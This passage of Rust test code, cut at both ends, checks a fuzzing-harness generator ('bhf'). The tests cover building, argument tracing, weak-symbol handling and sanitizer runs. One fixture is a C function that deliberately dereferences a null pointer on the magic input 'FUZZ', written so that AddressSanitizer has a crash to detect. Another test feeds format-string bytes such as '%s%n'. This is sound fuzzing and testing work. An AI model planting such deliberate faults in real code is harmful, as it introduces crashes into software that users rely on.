        let c_runtime = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../../c_runtime")
            .canonicalize()
            .expect("c_runtime dir");
        let driver = out.join("drive_record.c");
        fs::write(
            &driver,
            "#include <stddef.h>\n#include <stdint.h>\n\
             static int parse_record(const uint8_t *data, size_t size) {\n\
             \x20   if (size >= 4 && data[0]=='F' && data[1]=='U' && data[2]=='Z' && data[3]=='Z') {\n\
             \x20       volatile int *p = 0; *p = 1;\n\
             \x20   }\n\
             \x20   return 0;\n\
             }\n\
             int LLVMFuzzerTestOneInput(const uint8_t *data, size_t size) {\n\
             \x20   return parse_record(data, size);\n\
             }\n",
        )
        .unwrap();
        let mut args = direct_args("c_passthrough_libfuzzer", out.clone());
        args.target = cfunction("LLVMFuzzerTestOneInput");
        args.params = vec![
            CParameter {
                name: "data".to_owned(),
                c_type: "const uint8_t *".to_owned(),
            },
            CParameter {
                name: "size".to_owned(),
                c_type: "size_t".to_owned(),
            },
        ];
        args.target_includes_dirs = vec![out.clone()];
        args.target_sources = vec![driver.clone()];
        args.c_runtime_include = c_runtime;
        generate_c_direct_harness(args).unwrap();
        assert!(
            !out.join("bhf_libfuzzer.c").exists(),
            "no shim for a passthrough"
        );

        let build = std::process::Command::new("make")
            .arg("libfuzzer")
            .current_dir(&out)
            .output()
            .expect("run make");
        assert!(
            build.status.success(),
            "make libfuzzer failed:\nstdout={}\nstderr={}",
            String::from_utf8_lossy(&build.stdout),
            String::from_utf8_lossy(&build.stderr)
        );
        let bin = out.join(format!("main_libfuzzer{}", std::env::consts::EXE_SUFFIX));
        let crash = out.join("crash.bin");
        fs::write(&crash, b"FUZZ....").unwrap();
        let r = crate::harness_command(&bin).arg(&crash).output().unwrap();
        let err = String::from_utf8_lossy(&r.stderr);
        assert!(
            !r.status.success(),
            "magic input must crash, stderr:\n{err}"
        );
        assert!(err.contains("AddressSanitizer"), "{err}");
        fs::remove_dir_all(&out).ok();
    }

    fn copy_c_runtime_to(dir: &Path) {
        let runtime = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../../c_runtime")
            .canonicalize()
            .expect("c_runtime dir");
        fs::create_dir_all(dir).unwrap();
        for entry in fs::read_dir(&runtime).unwrap().flatten() {
            if entry.path().is_file() {
                fs::copy(entry.path(), dir.join(entry.file_name())).unwrap();
            }
        }
    }

    /// A generated harness built with bhf's driver hands the target's return
    /// value to the driver's differential observation (#345): the run's
    /// record holds one observation, and two builds whose targets return
    /// different values observe different things on the same input.
    #[cfg(unix)]
    #[test]
    fn a_generated_harness_observes_the_targets_return_value() {
        let clang_ok = Command::new("clang")
            .arg("--version")
            .output()
            .is_ok_and(|o| o.status.success());
        if !clang_ok {
            eprintln!("skipping: clang unavailable");
            return;
        }
        let (_root_guard, root) = temp_dir("diff result");
        let runtime = root.join("c_runtime");
        copy_c_runtime_to(&runtime);
        let source = root.join("record.c");
        fs::write(
            &source,
            "#include <stddef.h>\n\
             int parse_record(const unsigned char *data, size_t len) {\n\
             \x20   return len ? data[0] + OFFSET : -1;\n\
             }\n",
        )
        .unwrap();
        let out = root.join("harnesses/H-RESULT");
        let mut args = direct_args("parse_record", out.clone());
        args.source_path = source.clone();
        args.params = vec![
            CParameter {
                name: "data".to_owned(),
                c_type: "const unsigned char *".to_owned(),
            },
            CParameter {
                name: "len".to_owned(),
                c_type: "size_t".to_owned(),
            },
        ];
        args.target_sources = vec![source.clone()];
        args.c_runtime_include = runtime.clone();
        generate_c_direct_harness(args).expect("harness generates");
        let input = root.join("input.bin");
        fs::write(&input, b"R").unwrap();
        // The record a build with `OFFSET` writes for `input`.
        let observe = |offset: u32| -> Vec<u8> {
            let bin = root.join(format!("main-{offset}"));
            let built = Command::new("clang")
                .current_dir(&out)
                .args(["-O1", "-DBHF_EXTERNAL_DRIVER", "-I"])
                .arg(&runtime)
                .arg(format!("-DOFFSET={offset}"))
                .arg("-o")
                .arg(&bin)
                .arg("main.c")
                .arg(&source)
                .arg(runtime.join("bhf_driver.c"))
                .output()
                .unwrap();
            assert!(
                built.status.success(),
                "{}",
                String::from_utf8_lossy(&built.stderr)
            );
            let record = root.join(format!("record-{offset}"));
            let ran = Command::new(&bin)
                .arg(&input)
                .env("BHF_DIFF_SHM", &record)
                .output()
                .unwrap();
            assert!(ran.status.success(), "{ran:?}");
            fs::read(&record).unwrap()
        };
        let word = |record: &[u8], at: usize| {
            u32::from_ne_bytes([record[at], record[at + 1], record[at + 2], record[at + 3]])
        };
        let first = observe(0);
        assert_eq!(first.len(), 16);
        assert_eq!(word(&first, 12), 1, "the run returned");
        assert_eq!(word(&first, 8), 1, "one observation: the target's result");
        assert_eq!(
            observe(0)[..8],
            first[..8],
            "the same build observes the same"
        );
        assert_ne!(observe(1)[..8], first[..8], "another result, another hash");
    }

    /// The undefined weak symbols of `main.c` in `dir`, compiled with `flags`
    /// (with `runtime` on the include path).
    #[cfg(target_os = "linux")]
    fn undefined_weak_symbols(dir: &Path, runtime: &Path, flags: &[&str]) -> Vec<String> {
        let object = dir.join("main.o");
        let built = Command::new("clang")
            .current_dir(dir)
            .args(["-O1", "-c", "-I"])
            .arg(runtime)
            .args(flags)
            .arg("-o")
            .arg(&object)
            .arg("main.c")
            .output()
            .unwrap();
        assert!(
            built.status.success(),
            "{flags:?}: {}",
            String::from_utf8_lossy(&built.stderr)
        );
        let symbols = Command::new("nm").arg(&object).output().unwrap();
        let mut weak: Vec<String> = String::from_utf8_lossy(&symbols.stdout)
            .lines()
            .filter_map(|line| {
                // An undefined weak symbol is `w` (or `v`, an object) with no address.
                let mut fields = line.split_whitespace();
                match (fields.next(), fields.next(), fields.next()) {
                    (Some("w" | "v"), Some(name), None) => Some(name.to_owned()),
                    _ => None,
                }
            })
            .collect();
        weak.sort();
        weak
    }

    /// The predefined macros of a macOS build in place of Linux's.
    #[cfg(target_os = "linux")]
    const MACOS_PREDEFINES: &[&str] = &[
        "-D__APPLE__",
        "-D__MACH__",
        "-U__ELF__",
        "-U__linux__",
        "-U__linux",
        "-Ulinux",
        "-U__gnu_linux__",
    ];

    /// A macOS build of the generated harness references no symbol only
    /// weakly: Mach-O fails the link of a weak reference to a symbol no image
    /// defines, and the runtrace shim whose hooks the harness references
    /// weakly on Linux is not built for macOS. The harness is compiled here
    /// with the predefined macros of a macOS build in place of Linux's.
    #[cfg(target_os = "linux")]
    #[test]
    fn a_macos_build_of_the_harness_makes_no_unresolvable_weak_reference() {
        let tools = ["clang", "nm"].iter().all(|tool| {
            Command::new(tool)
                .arg("--version")
                .output()
                .is_ok_and(|o| o.status.success())
        });
        if !tools {
            eprintln!("skipping: clang/nm unavailable");
            return;
        }
        let (_root_guard, root) = temp_dir("macho weak");
        let runtime = root.join("c_runtime");
        copy_c_runtime_to(&runtime);
        let out = root.join("harnesses/H-WEAK");
        let source = root.join("record.c");
        fs::write(
            &source,
            "#include <stddef.h>\n\
             int parse_record(const unsigned char *data, size_t len) {\n\
             \x20   return len ? data[0] : 0;\n\
             }\n",
        )
        .unwrap();
        let mut args = direct_args("parse_record", out.clone());
        args.source_path = source.clone();
        args.params = vec![
            CParameter {
                name: "data".to_owned(),
                c_type: "const unsigned char *".to_owned(),
            },
            CParameter {
                name: "len".to_owned(),
                c_type: "size_t".to_owned(),
            },
        ];
        args.target_sources = vec![source];
        args.c_runtime_include = runtime.clone();
        generate_c_direct_harness(args).expect("harness generates");
        let linux = undefined_weak_symbols(&out, &runtime, &["-DBHF_EXTERNAL_DRIVER"]);
        assert!(
            linux.iter().any(|name| name == "bhf_shim_set_fuzz_input"),
            "{linux:?}"
        );
        let macos = undefined_weak_symbols(
            &out,
            &runtime,
            &[&["-DBHF_EXTERNAL_DRIVER"], MACOS_PREDEFINES].concat(),
        );
        assert_eq!(macos, Vec::<String>::new());
    }

    /// The same for a passthrough harness around a project's
    /// `LLVMFuzzerTestOneInput` built without bhf's driver, as the AFL++ lane
    /// and a capsule's build script build it: its own `main` calls the
    /// project's `LLVMFuzzerInitialize` when the project defines one.
    #[cfg(target_os = "linux")]
    #[test]
    fn a_macos_build_of_a_standalone_passthrough_harness_makes_no_unresolvable_weak_reference() {
        let tools = ["clang", "nm"].iter().all(|tool| {
            Command::new(tool)
                .arg("--version")
                .output()
                .is_ok_and(|o| o.status.success())
        });
        if !tools {
            eprintln!("skipping: clang/nm unavailable");
            return;
        }
        let (_root_guard, root) = temp_dir("macho weak passthrough");
        let runtime = root.join("c_runtime");
        copy_c_runtime_to(&runtime);
        let out = root.join("harnesses/H-WEAK-PT");
        let source = root.join("fuzz_record.c");
        fs::write(
            &source,
            "#include <stddef.h>\n#include <stdint.h>\n\
             int LLVMFuzzerTestOneInput(const uint8_t *data, size_t size) {\n\
             \x20   return size && data[0] == 'Q';\n\
             }\n",
        )
        .unwrap();
        let mut args = direct_args("LLVMFuzzerTestOneInput", out.clone());
        args.target = cfunction("LLVMFuzzerTestOneInput");
        args.source_path = source.clone();
        args.params = vec![
            CParameter {
                name: "data".to_owned(),
                c_type: "const uint8_t *".to_owned(),
            },
            CParameter {
                name: "size".to_owned(),
                c_type: "size_t".to_owned(),
            },
        ];
        args.target_sources = vec![source];
        args.c_runtime_include = runtime.clone();
        generate_c_direct_harness(args).expect("harness generates");
        for lane in [&[][..], &["-DBHF_AFL"][..]] {
            let linux = undefined_weak_symbols(&out, &runtime, lane);
            assert!(
                linux.iter().any(|name| name == "LLVMFuzzerInitialize"),
                "{lane:?}: {linux:?}"
            );
            let macos = undefined_weak_symbols(&out, &runtime, &[lane, MACOS_PREDEFINES].concat());
            assert_eq!(macos, Vec::<String>::new(), "{lane:?}");
        }
    }

    /// A source tree, include dir and runtime dir whose paths contain spaces and
    /// parentheses must generate, build and run, not be refused or word-split.
    #[test]
    fn harness_builds_from_paths_with_spaces() {
        let make_ok = Command::new("make")
            .arg("--version")
            .output()
            .is_ok_and(|o| o.status.success());
        let clang_ok = Command::new("clang")
            .arg("--version")
            .output()
            .is_ok_and(|o| o.status.success());
        if !make_ok || !clang_ok {
            eprintln!("skipping spaced-path e2e: clang/make unavailable");
            return;
        }
        let (_root_guard, root) = temp_dir("spaced paths");
        let src_dir = root.join("My Proj (copy)/src lib");
        let inc_dir = root.join("My Proj (copy)/include dir");
        let runtime = root.join("tool's runtime/c_runtime");
        let out = root.join("work dir/harnesses/H-SPACED");
        fs::create_dir_all(&src_dir).unwrap();
        fs::create_dir_all(&inc_dir).unwrap();
        copy_c_runtime_to(&runtime);
        fs::write(
            inc_dir.join("record.h"),
            "#include <stddef.h>\nint parse_record(const unsigned char *data, size_t len);\n",
        )
        .unwrap();
        let source = src_dir.join("record.c");
        fs::write(
            &source,
            "#include \"record.h\"\n\
             int parse_record(const unsigned char *data, size_t len) {\n\
             \x20   return len ? data[len - 1] : 0;\n\
             }\n",
        )
        .unwrap();
        let mut args = direct_args("parse_record", out.clone());
        args.source_path = source.clone();
        args.params = vec![
            CParameter {
                name: "data".to_owned(),
                c_type: "const unsigned char *".to_owned(),
            },
            CParameter {
                name: "len".to_owned(),
                c_type: "size_t".to_owned(),
            },
        ];
        args.target_includes = vec!["record.h".to_owned()];
        args.target_includes_dirs = vec![inc_dir.clone()];
        args.target_sources = vec![source.clone()];
        args.target_declared_in_header = true;
        args.c_runtime_include = runtime.clone();
        generate_c_direct_harness(args).expect("spaced paths are accepted");

        let makefile = fs::read_to_string(out.join("Makefile")).unwrap();
        assert!(
            makefile.contains(&format!(
                "-iquote \"{}\"",
                crate::build_safety::make_path(&inc_dir)
            )) && makefile.contains(&format!(" \"{}\"", crate::build_safety::make_path(&source))),
            "spaced paths must be double-quoted in the Makefile:\n{makefile}"
        );
        let build = Command::new("make")
            .arg("main")
            .current_dir(&out)
            .output()
            .expect("run make");
        assert!(
            build.status.success(),
            "make main failed:\n{}\n{}",
            String::from_utf8_lossy(&build.stdout),
            String::from_utf8_lossy(&build.stderr)
        );
        let input = out.join("input.bin");
        fs::write(&input, b"record").unwrap();
        let run = crate::harness_command(out.join("main"))
            .arg(&input)
            .output()
            .unwrap();
        assert!(
            run.status.success(),
            "{}",
            String::from_utf8_lossy(&run.stderr)
        );
        fs::remove_dir_all(&root).ok();
    }

    #[test]
    fn generated_c_harness_names_its_input_format_version() {
        let (_out_guard, out) = temp_dir("format_version");
        let mut args = direct_args("parse_record", out.clone());
        args.params = vec![CParameter {
            name: "flags".to_owned(),
            c_type: "unsigned int".to_owned(),
        }];
        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        let stamp = format!("/* bhf harness format {} */", crate::HARNESS_FORMAT_VERSION);
        assert!(main.contains(&stamp), "missing {stamp:?} in:\n{main}");
        fs::remove_dir_all(&out).ok();
    }

    /// Build a direct C harness for `name(params)` defined in `source`, or
    /// `None` (skipping) when clang or make is missing.
    fn build_c_harness(
        name: &str,
        params: &[(&str, &str)],
        source: &str,
    ) -> Option<(tempfile::TempDir, PathBuf)> {
        build_c_harness_in(name, params, source, None)
    }

    /// [`build_c_harness`], with the target's types and prototype in a header
    /// (`widget.h`) the harness includes and reads type definitions from.
    fn build_c_harness_in(
        name: &str,
        params: &[(&str, &str)],
        source: &str,
        header: Option<&str>,
    ) -> Option<(tempfile::TempDir, PathBuf)> {
        let tools = ["make", "clang"].iter().all(|tool| {
            Command::new(tool)
                .arg("--version")
                .output()
                .is_ok_and(|o| o.status.success())
        });
        if !tools {
            eprintln!("skipping {name} build: clang/make unavailable");
            return None;
        }
        let (_out_guard, out) = temp_dir(name);
        let target_c = out.join("target.c");
        fs::write(&target_c, source).unwrap();
        let mut args = direct_args(name, out.clone());
        args.params = params
            .iter()
            .map(|(name, c_type)| CParameter {
                name: (*name).to_owned(),
                c_type: (*c_type).to_owned(),
            })
            .collect();
        args.target_sources = vec![target_c];
        args.c_runtime_include = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../../c_runtime")
            .canonicalize()
            .expect("c_runtime dir");
        if let Some(header) = header {
            fs::write(out.join("widget.h"), header).unwrap();
            args.target_includes = vec!["widget.h".to_owned()];
            args.target_includes_dirs = vec![out.clone()];
            args.target_declared_in_header = true;
            args.type_defs = vec![c_parser::parse_c_type_defs(header).unwrap()];
        }
        generate_c_direct_harness(args).unwrap();
        let build = Command::new("make")
            .arg("main")
            .current_dir(&out)
            .output()
            .expect("run make");
        assert!(
            build.status.success(),
            "make main failed:\n{}\n{}\n{}",
            String::from_utf8_lossy(&build.stdout),
            String::from_utf8_lossy(&build.stderr),
            fs::read_to_string(out.join("main.c")).unwrap_or_default()
        );
        Some((_out_guard, out))
    }

    /// A plugin that the project builds with bhf's flags loads into the harness,
    /// whatever the sanitizers: it takes the word for the deepest stack from there.
    #[cfg(target_os = "linux")]
    #[test]
    fn a_plugin_finds_the_word_for_the_deepest_stack_in_the_harness() {
        let params = [("data", "const uint8_t *"), ("size", "size_t")];
        let host = "#include <dlfcn.h>\n#include <stdint.h>\n#include <stdio.h>\n\
                    int opens_plugin(const uint8_t *data, size_t size) {\n\
                        void *plugin = dlopen(\"./plugin.so\", RTLD_NOW);\n\
                        puts(plugin ? \"loaded\" : dlerror());\n\
                        if (!plugin) return 1;\n\
                        int (*parse)(const uint8_t *, size_t);\n\
                        *(void **)&parse = dlsym(plugin, \"parse\");\n\
                        return parse(data, size);\n\
                    }\n";
        let Some((_guard, out)) = build_c_harness("opens_plugin", &params, host) else {
            return;
        };
        let plugin = "#include <stddef.h>\n#include <stdint.h>\n\
                      __attribute__((noinline)) int odd(int byte) { return byte & 1; }\n\
                      int parse(const uint8_t *data, size_t size) {\n\
                          return size && odd(data[0]) ? 1 + odd(data[size - 1]) : 0;\n\
                      }\n";
        fs::write(out.join("plugin.c"), plugin).unwrap();
        fs::write(out.join("input"), "input").unwrap();
        for sanitizer in ["none", "undefined", "thread", "address"] {
            let coverage = crate::compiler_family::CLANG_COUNTER_COVERAGE;
            let flags = match sanitizer {
                "none" => format!("-O1 {coverage}"),
                named => format!("-O1 -fsanitize={named} {coverage}"),
            };
            let mut library = Command::new("clang");
            library.args(flags.split(' '));
            library.args(["-shared", "-fPIC", "-o", "plugin.so", "plugin.c"]);
            let mut make = Command::new("make");
            make.args(["main", &format!("BHF_CFLAGS={flags}")]);
            for build in [&mut library, &mut make] {
                let built = build.current_dir(&out).output().unwrap();
                assert!(built.status.success(), "{sanitizer}: {built:?}");
            }
            let mut harness = crate::harness_command(out.join("main"));
            let ran = harness.arg("input").current_dir(&out).output().unwrap();
            let said = String::from_utf8_lossy(&ran.stdout);
            assert!(said.contains("loaded"), "{sanitizer}: {ran:?}");
        }
    }

    /// The traced harness source must not add a warning a project's
    /// `-Werror` build would turn into a failure.
    fn assert_compiles_warning_free(out: &Path) {
        let runtime = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../c_runtime");
        let mut check = Command::new("clang");
        // The Microsoft C runtime deprecates standard functions (`getenv`)
        // in favour of its own; that is no defect of the harness.
        if cfg!(windows) {
            check.arg("-D_CRT_SECURE_NO_WARNINGS");
        }
        let check = check
            .args(["-fsyntax-only", "-Wall", "-Wextra", "-Werror"])
            .arg("-I")
            .arg(&runtime)
            .arg(out.join("main.c"))
            .output()
            .expect("run clang");
        assert!(
            check.status.success(),
            "warnings in the generated harness:\n{}",
            String::from_utf8_lossy(&check.stderr)
        );
    }

    /// Run a built harness on `input` with `BHF_TRACE_ARGS` set to `trace` and
    /// return its `BHF_ARG` lines as JSON.
    fn traced_args(out: &Path, input: &[u8], trace: Option<&str>) -> Vec<serde_json::Value> {
        let path = out.join("traced-input.bin");
        fs::write(&path, input).unwrap();
        let mut command = crate::harness_command(out.join("main"));
        command.arg(&path).env_remove("BHF_TRACE_ARGS");
        if let Some(trace) = trace {
            command.env("BHF_TRACE_ARGS", trace);
        }
        let run = command.output().unwrap();
        let stderr = String::from_utf8_lossy(&run.stderr);
        assert!(run.status.success(), "harness failed:\n{stderr}");
        stderr
            .lines()
            .filter_map(|line| line.strip_prefix("BHF_ARG "))
            .map(|json| serde_json::from_str(json).unwrap_or_else(|e| panic!("{e}: {json}")))
            .collect()
    }

    fn traced<'a>(
        args: &'a [serde_json::Value],
        name: &str,
        phase: Option<&str>,
    ) -> &'a serde_json::Value {
        args.iter()
            .find(|arg| arg["name"] == name && arg.get("phase").and_then(|p| p.as_str()) == phase)
            .unwrap_or_else(|| panic!("no {name} ({phase:?}) line in {args:#?}"))
    }

    /// The static decode of arg-layout.json gives the values and byte spans
    /// the built harness's own argument trace prints, for every statically
    /// decodable parameter, over inputs of several lengths.
    #[test]
    fn built_c_harness_layout_decodes_like_its_argument_trace() {
        let header = "#include <stdint.h>\n#include <stddef.h>\n#include <stdbool.h>\n\
             typedef unsigned int u32_t;\n\
             enum widget_mode { WM_FAST, WM_SAFE, WM_SLOW };\n\
             int widget_parse(const unsigned char *data, u32_t bit_index, bool strict,\n\
             \x20                int8_t bias, unsigned short width, enum widget_mode mode,\n\
             \x20                const char *label, uint64_t big, double scale);\n";
        let Some((_out_guard, out)) = build_c_harness_in(
            "widget_parse",
            &[
                ("data", "const unsigned char *"),
                ("bit_index", "u32_t"),
                ("strict", "bool"),
                ("bias", "int8_t"),
                ("width", "unsigned short"),
                ("mode", "enum widget_mode"),
                ("label", "const char *"),
                ("big", "uint64_t"),
                ("scale", "double"),
            ],
            "#include \"widget.h\"\n\
             int widget_parse(const unsigned char *data, u32_t bit_index, bool strict,\n\
             \x20                int8_t bias, unsigned short width, enum widget_mode mode,\n\
             \x20                const char *label, uint64_t big, double scale) {\n\
             \x20   return data[0] + (int)bit_index + strict + bias + width + (int)mode\n\
             \x20          + label[0] + (int)big + (int)scale;\n\
             }\n",
            Some(header),
        ) else {
            return;
        };
        let layout = crate::arg_layout::ArgLayout::read(&out).unwrap().unwrap();
        let mut inputs: Vec<Vec<u8>> = vec![Vec::new(), vec![0xff], vec![0x41; 9]];
        inputs.push(
            (0u8..64)
                .map(|b| b.wrapping_mul(37).wrapping_add(3) | 1)
                .collect(),
        );
        inputs.push((0u8..40).map(|b| 0xff - b).collect());
        for input in inputs {
            let lines = traced_args(&out, &input, Some("1"));
            for stat in layout.decode(&input) {
                assert!(stat.decoded, "{stat:?}");
                let trace = traced(&lines, &stat.name, None);
                assert_eq!(
                    serde_json::json!(stat.span),
                    trace["span"],
                    "{}: static {stat:?} vs traced {trace} on {input:02x?}",
                    stat.name
                );
                match &stat.value {
                    Some(value) if stat.decoder == "enum_member" => {
                        // The trace prints the member's value; these are 0, 1, 2.
                        let members = ["WM_FAST", "WM_SAFE", "WM_SLOW"];
                        let at: usize = trace["value"].as_str().unwrap().parse().unwrap();
                        assert_eq!(members[at], value, "on {input:02x?}");
                    }
                    Some(value) => assert_eq!(
                        trace["value"],
                        serde_json::json!(value),
                        "{} on {input:02x?}",
                        stat.name
                    ),
                    None => {
                        let preview = stat.preview_hex.clone().unwrap_or_default();
                        let traced_preview = trace["preview_hex"].as_str().unwrap_or_default();
                        assert!(
                            preview.starts_with(traced_preview),
                            "{}: {preview} vs {traced_preview}",
                            stat.name
                        );
                    }
                }
            }
        }
        fs::remove_dir_all(&out).ok();
    }

    /// C strings decode statically the way the harness reads and traces
    /// them, up to the first NUL among their bytes (a length-prefixed format
    /// string and a `const char *` view of the remaining input), and a
    /// parameter the harness gives a constant decodes to that constant.
    #[test]
    fn built_c_harness_strings_and_constants_decode_like_its_argument_trace() {
        let Some((_out_guard, out)) = build_c_harness_in(
            "parse_flags",
            &[
                ("flags", "unsigned int"),
                ("fmt", "const char *"),
                ("path", "const char *"),
                ("count", "long"),
                ("tag", "unsigned char"),
            ],
            "#include <string.h>\n\
             int parse_flags(unsigned int flags, const char *fmt, const char *path, long count,\n\
             \x20               unsigned char tag) {\n\
             \x20   return (int)(flags + strlen(fmt) + (count > 0 ? strnlen(path, (size_t)count) : 0)\n\
             \x20                + tag);\n\
             }\n",
            None,
        ) else {
            return;
        };
        let layout = crate::arg_layout::ArgLayout::read(&out).unwrap().unwrap();
        let flags = layout.params().find(|p| p.name == "flags").unwrap();
        assert_eq!(
            (flags.decoder.as_str(), flags.fixed_value),
            ("fixed", Some(0)),
            "{flags:?}"
        );
        let mut inputs: Vec<Vec<u8>> = vec![
            Vec::new(),
            b"\x05\x00ab\x00cd\x07xyz\x00".to_vec(),
            b"\x04\x00%d\x00\x00\x09path\x00tail".to_vec(),
            b"\x02\x00hi\x01ab".to_vec(),
            b"\xff\xff%s%n".to_vec(),
        ];
        inputs.push(
            (0u8..42)
                .map(|b| b.wrapping_mul(73).wrapping_add(11))
                .collect(),
        );
        for input in inputs {
            let lines = traced_args(&out, &input, Some("1"));
            let decoded = layout.decode(&input);
            for line in &lines {
                let name = line["name"].as_str().unwrap();
                let stat = decoded
                    .iter()
                    .find(|arg| arg.name == name)
                    .unwrap_or_else(|| panic!("{name} not in {decoded:?}"));
                assert!(stat.decoded, "{stat:?}");
                let field = |key: &str| line.get(key).cloned().unwrap_or(serde_json::Value::Null);
                assert_eq!(
                    serde_json::json!(stat.span),
                    field("span"),
                    "{name} on {input:02x?}"
                );
                assert_eq!(
                    serde_json::json!(stat.value),
                    field("value"),
                    "{name} on {input:02x?}"
                );
                assert_eq!(
                    serde_json::json!(stat.len),
                    field("len"),
                    "{name} on {input:02x?}"
                );
                assert_eq!(
                    serde_json::json!(stat.preview_hex),
                    field("preview_hex"),
                    "{name} on {input:02x?}"
                );
            }
        }
        fs::remove_dir_all(&out).ok();
    }

    /// With BHF_TRACE_ARGS=1 a built C harness prints each decoded parameter:
    /// scalars with their value and the bytes they came from, a length-prefixed
    /// string with its length and bytes, a whole-input buffer with its address,
    /// allocation and preview, and an out-pointer before and after the call.
    /// Without the variable it prints nothing.
    #[test]
    fn built_c_harness_traces_each_decoded_argument() {
        let Some((_out_guard, out)) = build_c_harness(
            "widget_scan",
            &[
                ("data", "const unsigned char *"),
                ("bit_index", "unsigned int"),
                ("width", "unsigned short"),
                ("label", "const char *"),
                ("score", "int *"),
            ],
            "int widget_scan(const unsigned char *data, unsigned int bit_index,\n\
             \x20                unsigned short width, const char *label, int *score) {\n\
             \x20   *score = (int)width + (label[0] == 'A');\n\
             \x20   return data[0] + (int)(bit_index & 1u);\n\
             }\n",
        ) else {
            return;
        };
        assert_compiles_warning_free(&out);
        let input = [
            0x40, 0xe2, 0x01, 0x00, 0x2a, 0x00, 0x00, 0x00, 0x03, 0x00, b'A', b'B', b'C',
        ];
        assert!(traced_args(&out, &input, None).is_empty());
        assert!(traced_args(&out, &input, Some("0")).is_empty());
        let args = traced_args(&out, &input, Some("1"));

        let data = traced(&args, "data", None);
        assert_eq!(data["call"], "target");
        assert_eq!(data["i"], 0);
        assert_eq!(data["role"], "param");
        assert_eq!(data["type"], "const unsigned char *");
        // The whole-input buffer takes what the other parameters left: here,
        // nothing, so it is the 8-byte zeroed floor allocation.
        assert_eq!(data["span"], serde_json::json!([13, 13]));
        assert_eq!(data["len"], 0);
        assert_eq!(data["alloc_size"], 8);
        assert_eq!(data["preview_hex"], "");
        assert!(data["ptr"].as_str().unwrap().starts_with("0x"));

        let bit_index = traced(&args, "bit_index", None);
        assert_eq!(bit_index["value"], "123456");
        assert_eq!(bit_index["span"], serde_json::json!([0, 4]));
        let width = traced(&args, "width", None);
        assert_eq!(width["value"], "42");
        assert_eq!(width["span"], serde_json::json!([4, 8]));

        let label = traced(&args, "label", None);
        assert_eq!(label["span"], serde_json::json!([8, 13]));
        assert_eq!(label["len"], 3);
        assert_eq!(label["alloc_size"], 4);
        assert_eq!(label["preview_hex"], "414243");
        assert_eq!(label["decoder"], "bhf_c_string(4096)");

        let score = traced(&args, "score", None);
        assert_eq!(score["role"], "out");
        assert_eq!(score["value"], "0");
        assert_eq!(traced(&args, "score", Some("after"))["value"], "43");
        fs::remove_dir_all(&out).ok();
    }

    /// A `(buffer, length)` pair traces the buffer as a view of the input and
    /// the length as the input size; a scalar after it reads the cursor.
    #[test]
    fn built_c_harness_traces_a_paired_buffer() {
        let Some((_out_guard, out)) = build_c_harness(
            "widget_parse",
            &[
                ("buf", "const unsigned char *"),
                ("len", "size_t"),
                ("bias", "int"),
            ],
            "#include <stddef.h>\n\
             int widget_parse(const unsigned char *buf, size_t len, int bias) {\n\
             \x20   return len ? buf[0] + bias : bias;\n\
             }\n",
        ) else {
            return;
        };
        assert_compiles_warning_free(&out);
        // The scalar takes the first bytes, and the (buffer, length) pair the
        // bytes after them: no input byte is both.
        let args = traced_args(&out, &[7, 0, 0, 0, 9, 8], Some("1"));
        let bias = traced(&args, "bias", None);
        assert_eq!(bias["value"], "7");
        assert_eq!(bias["span"], serde_json::json!([0, 4]));
        let buf = traced(&args, "buf", None);
        assert_eq!(buf["span"], serde_json::json!([4, 6]));
        assert_eq!(buf["len"], 2);
        assert_eq!(buf["preview_hex"], "0908");
        assert_eq!(traced(&args, "len", None)["value"], "2");
        fs::remove_dir_all(&out).ok();
    }

    /// A lone byte pointer (no length partner) gets the bytes left after the
    /// scalars decoded with it, never their bytes again.
    #[test]
    fn built_c_harness_gives_a_lone_buffer_the_bytes_after_the_scalars() {
        let Some((_out_guard, out)) = build_c_harness(
            "widget_bits",
            &[
                ("data", "const uint8_t *"),
                ("bit_index", "uint32_t"),
                ("width", "uint32_t"),
            ],
            "#include <stdint.h>\n\
             int widget_bits(const uint8_t *data, uint32_t bit_index, uint32_t width) {\n\
             \x20   return data[0] + (int)(bit_index & width);\n\
             }\n",
        ) else {
            return;
        };
        assert_compiles_warning_free(&out);
        let input = [1, 0, 0, 0, 2, 0, 0, 0, 0xaa, 0xbb, 0xcc];
        let args = traced_args(&out, &input, Some("1"));
        assert_eq!(traced(&args, "bit_index", None)["value"], "1");
        assert_eq!(
            traced(&args, "bit_index", None)["span"],
            serde_json::json!([0, 4])
        );
        assert_eq!(traced(&args, "width", None)["value"], "2");
        assert_eq!(
            traced(&args, "width", None)["span"],
            serde_json::json!([4, 8])
        );
        let data = traced(&args, "data", None);
        assert_eq!(data["span"], serde_json::json!([8, 11]));
        assert_eq!(data["len"], 3);
        assert_eq!(data["alloc_size"], 8);
        assert_eq!(data["preview_hex"], "aabbcc");
        // Flipping a scalar's byte no longer changes the buffer, and back.
        let mut flipped = input;
        flipped[0] ^= 0xff;
        let args = traced_args(&out, &flipped, Some("1"));
        assert_eq!(traced(&args, "data", None)["preview_hex"], "aabbcc");
        assert_eq!(traced(&args, "bit_index", None)["value"], "254");
        fs::remove_dir_all(&out).ok();
    }

    /// The buffer-length dimension is recorded (in the source stamp and in
    /// arg-layout.json) only for a harness it sized a buffer of: a `const
    /// void *` view becomes a sized copy and is recorded, while a buffer
    /// paired with its length keeps the bytes left and records nothing.
    #[test]
    fn the_length_dimension_is_recorded_only_where_it_sizes_a_buffer() {
        let _dimension = crate::scoped_buffer_len_dimension(true);
        let generate = |name: &str, params: &[(&str, &str)]| {
            let (_out_guard, out) = temp_dir(name);
            let mut args = direct_args(name, out.clone());
            args.params = params
                .iter()
                .map(|(name, c_type)| CParameter {
                    name: (*name).to_owned(),
                    c_type: (*c_type).to_owned(),
                })
                .collect();
            let result = generate_c_direct_harness(args).unwrap();
            let main = fs::read_to_string(&result.main_c).unwrap();
            let layout = crate::arg_layout::ArgLayout::read(&out).unwrap().unwrap();
            fs::remove_dir_all(&out).ok();
            (main, layout)
        };
        let (main, layout) = generate("view_sized", &[("p", "const void *"), ("x", "int")]);
        assert!(main.contains("bhf_take_sized_copy(&Cur"), "{main}");
        assert!(main.contains("with an explicit buffer length"), "{main}");
        assert!(layout.buffer_len_dimension);

        let (main, layout) = generate(
            "pair_unsized",
            &[("buf", "const uint8_t *"), ("len", "size_t"), ("x", "int")],
        );
